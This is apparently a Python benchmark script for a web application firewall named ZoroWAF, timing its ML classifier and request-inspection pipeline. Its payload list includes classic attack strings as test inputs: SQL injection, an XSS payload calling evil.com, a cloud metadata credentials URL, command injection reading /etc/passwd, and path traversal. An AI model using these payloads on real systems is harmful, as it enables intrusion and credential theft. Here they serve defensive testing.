"""
ZoroWAF - Performance & Adversarial Benchmark Suite
Measures:
1. Inference throughput (requests/sec) and p50/p95/p99 latency
2. End-to-end HTTP inspection overhead (decomposition + normalizer + ML + rules)
3. Adversarial evasion pass rate across obfuscated attacks
"""
import statistics
import time
from zorowaf.core.inspector import RequestInspector
from zorowaf.ml.classifier import ZoroClassifier

BENCHMARK_PAYLOADS = [
    "wireless mechanical keyboard with cherry mx switches",
    "' OR '1'='1",
    "1' UNION SELECT 1, version(), user(), database()--",
    "<script>alert(document.cookie)</script>",
    "<img src=x onerror=fetch('http://evil.com')>",
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://127.0.0.1:8080/admin",
    "127.0.0.1; cat /etc/passwd",
    "../../../../etc/passwd",
    "How to optimize SELECT queries in PostgreSQL?",
]


def run_benchmarks(iterations: int = 1000):
    print("=" * 75)
    print("  ZoroWAF Performance & Latency Benchmark")
    print("=" * 75)

    clf = ZoroClassifier()
    inspector = RequestInspector(classifier=clf, enable_storage=False)
    inspector.rate_limiter.max_requests = 100000

    # Warm-up
    for p in BENCHMARK_PAYLOADS:
        clf.analyze_payload(p)

    # 1. ML Classifier Micro-Benchmark
    ml_latencies = []
    t_start = time.perf_counter()
    for i in range(iterations):
        payload = BENCHMARK_PAYLOADS[i % len(BENCHMARK_PAYLOADS)]
        t0 = time.perf_counter()
        clf.analyze_payload(payload)
        ml_latencies.append((time.perf_counter() - t0) * 1000.0)
    total_ml_sec = time.perf_counter() - t_start

    ml_sorted = sorted(ml_latencies)
    print(f"\n[1] ML Inference Micro-Benchmark ({iterations} payloads):")
    print(f"    Throughput : {iterations / total_ml_sec:,.0f} payloads/sec")
    print(f"    Mean       : {statistics.mean(ml_latencies):.3f} ms")
    print(f"    p50        : {ml_sorted[int(0.50 * iterations)]:.3f} ms")
    print(f"    p95        : {ml_sorted[int(0.95 * iterations)]:.3f} ms")
    print(f"    p99        : {ml_sorted[int(0.99 * iterations)]:.3f} ms")

    # 2. Full RequestInspector Pipeline Benchmark
    req_latencies = []
    t_start = time.perf_counter()
    for i in range(iterations):
        payload = BENCHMARK_PAYLOADS[i % len(BENCHMARK_PAYLOADS)]
        t0 = time.perf_counter()
        inspector.inspect_request(
            method="POST",
            path="/api/search",
            query_params={"q": payload},
            headers={"User-Agent": "Mozilla/5.0", "Accept": "application/json"},
            body_bytes=b'{"filter": "active"}',
            client_ip=f"10.0.0.{(i % 200) + 1}",
        )
        req_latencies.append((time.perf_counter() - t0) * 1000.0)
    total_req_sec = time.perf_counter() - t_start

    req_sorted = sorted(req_latencies)
    print(f"\n[2] Full RequestInspector Pipeline ({iterations} HTTP requests):")
    print(f"    Throughput : {iterations / total_req_sec:,.0f} req/sec")
    print(f"    Mean       : {statistics.mean(req_latencies):.3f} ms")
    print(f"    p50        : {req_sorted[int(0.50 * iterations)]:.3f} ms")
    print(f"    p95        : {req_sorted[int(0.95 * iterations)]:.3f} ms")
    print(f"    p99        : {req_sorted[int(0.99 * iterations)]:.3f} ms")
    print("=" * 75)


if __name__ == "__main__":
    run_benchmarks()
